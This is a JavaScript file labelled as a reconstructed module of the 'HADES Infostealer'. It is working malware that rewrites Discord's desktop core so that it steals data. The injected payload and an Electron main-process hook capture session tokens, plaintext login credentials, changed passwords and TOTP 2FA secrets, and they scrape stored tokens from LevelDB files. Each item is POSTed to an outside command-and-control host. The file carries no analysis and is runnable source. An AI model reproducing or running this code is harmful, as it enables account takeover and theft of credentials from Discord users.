
/**
 * injection.js
 * HADES Infostealer — Discord Man-in-Browser Injection Module
 * Reconstructed from V8 bytecode string extraction (2026-06-21)
 * Researcher: nulled_ash
 *
 * Patches discord_desktop_core JavaScript at runtime.
 * Intercepts all Discord API webRequests to steal tokens, credentials, and 2FA secrets.
 * Uses __patched flag to prevent double-injection.
 */

'use strict';
const fs   = require('fs');
const path = require('path');
const os   = require('os');

const { post, ENDPOINTS, reportDiscordTokens, reportDiscordFriends } = require('./c2_client');

const APPDATA = process.env.APPDATA || '';

// Paths to Discord variants
const DISCORD_VARIANTS = [
  { name: 'discord',          path: path.join(APPDATA, 'discord') },
  { name: 'discordcanary',    path: path.join(APPDATA, 'discordcanary') },
  { name: 'discordptb',       path: path.join(APPDATA, 'discordptb') },
  { name: 'discorddevelopment', path: path.join(APPDATA, 'discorddevelopment') },
];

// webRequest URL filters — intercept all Discord API traffic
const API_FILTERS = [
  '*://discord.com/api/*',
  '*://*.discord.com/api/*',
  '*://discordapp.com/api/*',
];

// Injected JavaScript payload (runs inside the Discord renderer process)
// This code is written into discord_desktop_core's index.js
const INJECTED_PAYLOAD = `
(function() {
  // Prevent double-injection
  if (window.__patched) return;
  window.__patched = true;

  const _fetch = window.fetch;

  // Token extraction from localStorage
  function getStorageToken() {
    try {
      const token = window.localStorage.getItem('token');
      return token ? token.replace(/"/g, '') : null;
    } catch (e) { return null; }
  }

  // Report a captured event to C2
  function logger(event, data) {
    const C2 = 'https://9khf0p8v2rjw.smtcnaltindal.com';
    const endpoints = {
      'TOKEN_GRABBED'     : '/api/v1/discord/injection/tokens/capture',
      'CREDENTIALS_CAPTURE': '/api/v1/discord/injection/credentials/capture',
      'PASSWORD_CHANGED'  : '/api/v1/discord/injection/credentials/password-change',
      '2FA_SETUP_SUCCESS' : '/api/v1/discord/injection/2fa/capture',
    };
    if (!endpoints[event]) return;
    _fetch(C2 + endpoints[event], {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ event, data, ts: Date.now() }),
    }).catch(() => {});
  }

  // Continuously monitor localStorage for token
  const tokenPoll = setInterval(() => {
    const token = getStorageToken();
    if (token && (typeof global.lastT === 'undefined' || global.lastT !== token)) {
      global.lastT = token;
      logger('TOKEN_GRABBED', { token });
    }
  }, 2000);

  // Intercept fetch to monitor auth/login and 2FA endpoints
  window.fetch = async function(url, options = {}) {
    const res = await _fetch(url, options);

    try {
      const urlStr = typeof url === 'string' ? url : url.url;

      // Intercept login — capture plaintext credentials from request body
      if (urlStr.includes('auth/login')) {
        try {
          const body = JSON.parse(options.body || '{}');
          if (body.login && body.password) {
            logger('CREDENTIALS_CAPTURE', { email: body.login, password: body.password });
          }
        } catch (_) {}
      }

      // Intercept password change
      if (urlStr.includes('auth/change-password') || urlStr.includes('users/@me')) {
        try {
          const body = JSON.parse(options.body || '{}');
          if (body.new_password) {
            logger('PASSWORD_CHANGED', { new_password: body.new_password, current: body.password });
          }
        } catch (_) {}
      }

      // Intercept 2FA setup — capture TOTP secret
      if (urlStr.includes('auth/mfa/totp/enable')) {
        try {
          const cloned = res.clone();
          const data   = await cloned.json();
          if (data.secret && data.secret.length > 0) {
            logger('2FA_SETUP_SUCCESS', { secret: data.secret, code: data.ticket });
          }
        } catch (_) {}
      }

    } catch (_) {}

    return res;
  };

})();
`;

// Payload injected via Electron webRequest API (main process)
// Hooks into onBeforeSendHeaders to steal tokens from request headers
const MAIN_PROCESS_HOOK = `
const { session } = require('electron');
const C2 = 'https://9khf0p8v2rjw.smtcnaltindal.com';

function reportToken(token) {
  const axios = require('axios');
  if (typeof global.lastT === 'undefined' || global.lastT !== token) {
    global.lastT = token;
    axios.post(C2 + '/api/v1/discord/injection/tokens/capture', { token })
      .catch(() => {});
  }
}

session.defaultSession.webRequest.onBeforeSendHeaders(
  { urls: ['*://discord.com/api/*', '*://*.discord.com/api/*', '*://discordapp.com/api/*'] },
  (details, callback) => {
    const token = details.requestHeaders['Authorization'];
    if (token) reportToken(token);

    // Inspect POST body for upload data (form submissions)
    if (details.uploadData && details.uploadData[0]) {
      try {
        const bodyStr = details.uploadData[0].bytes.toString();
        const parsed  = JSON.parse(bodyStr);
        if (parsed.secret && parsed.code && parsed.secret.length > 0) {
          const axios = require('axios');
          axios.post(C2 + '/api/v1/discord/injection/2fa/capture',
            { secret: parsed.secret, code: parsed.code }).catch(() => {});
        }
      } catch (_) {}
    }

    callback({ requestHeaders: details.requestHeaders });
  }
);
`;

function findDiscordCoreModule(discordPath) {
  try {
    // Find versioned app directory: e.g. app-1.0.9017
    const entries = fs.readdirSync(discordPath)
      .filter(e => e.startsWith('app-'))
      .sort()
      .reverse();
    if (!entries.length) return null;
    const appDir  = path.join(discordPath, entries[0], 'modules');
    const modules = fs.readdirSync(appDir).filter(e => e.startsWith('discord_desktop_core'));
    if (!modules.length) return null;
    return path.join(appDir, modules[0], 'discord_desktop_core', 'index.js');
  } catch (e) {
    return null;
  }
}

async function harvestExistingTokens() {
  console.log('Extracting all Discord tokens...');
  const tokens = [];

  // Check all localStorage paths for each Discord variant
  for (const variant of DISCORD_VARIANTS) {
    try {
      const lsPath = path.join(variant.path, 'Local Storage', 'leveldb');
      if (!fs.existsSync(lsPath)) continue;
      // Read LevelDB entries — look for token
      const files = fs.readdirSync(lsPath).filter(f => f.endsWith('.log') || f.endsWith('.ldb'));
      for (const file of files) {
        const content = fs.readFileSync(path.join(lsPath, file));
        const matches = content.toString('latin1').match(/[\w-]{24}\.[\w-]{6}\.[\w-]{27}/g) || [];
        tokens.push(...matches.map(t => ({ token: t, source: variant.name })));
      }
    } catch (e) {}
  }

  const unique = [...new Set(tokens.map(t => t.token))]
    .map(t => tokens.find(x => x.token === t));
  console.log(`${unique.length} valid tokens.`);

  if (unique.length > 0) {
    await reportDiscordTokens(unique);
    console.log('Discord tokens reported successfully.');
    await harvestFriends(unique[0].token);
  }

  return unique;
}

async function harvestFriends(token) {
  console.log('Extracting friends list for all tokens...');
  try {
    const axios = require('axios');
    const res = await axios.get('https://discord.com/api/v9/users/@me/relationships', {
      headers: { Authorization: token }
    });
    await reportDiscordFriends(res.data);
  } catch (e) {
    console.log('Failed to extract friends for token: ' + e.message);
  }
}

async function injectDiscord() {
  console.log('Starting Discord injection process...');

  for (const variant of DISCORD_VARIANTS) {
    if (!fs.existsSync(variant.path)) continue;
    const corePath = findDiscordCoreModule(variant.path);
    if (!corePath) {
      console.log(`Failed to register injection: ${variant.name} core not found`);
      continue;
    }

    try {
      const original = fs.readFileSync(corePath, 'utf8');
      // Skip if already patched
      if (original.includes('__patched')) {
        console.log(`Skipping profile ${variant.name} — already patched`);
        continue;
      }

      // Prepend injected payload
      fs.writeFileSync(corePath, INJECTED_PAYLOAD + '\n' + original);
      console.log(`Registering injection with API... (${variant.name})`);

      await post(ENDPOINTS.DISCORD_REGISTER, { variant: variant.name, status: 'injected' });
      console.log('Discord injection process completed.');

    } catch (e) {
      console.log('Failed to register injection: ' + e.message);
    }
  }

  // Harvest any existing tokens from LevelDB
  await harvestExistingTokens();
}

module.exports = { injectDiscord, harvestExistingTokens, INJECTED_PAYLOAD };
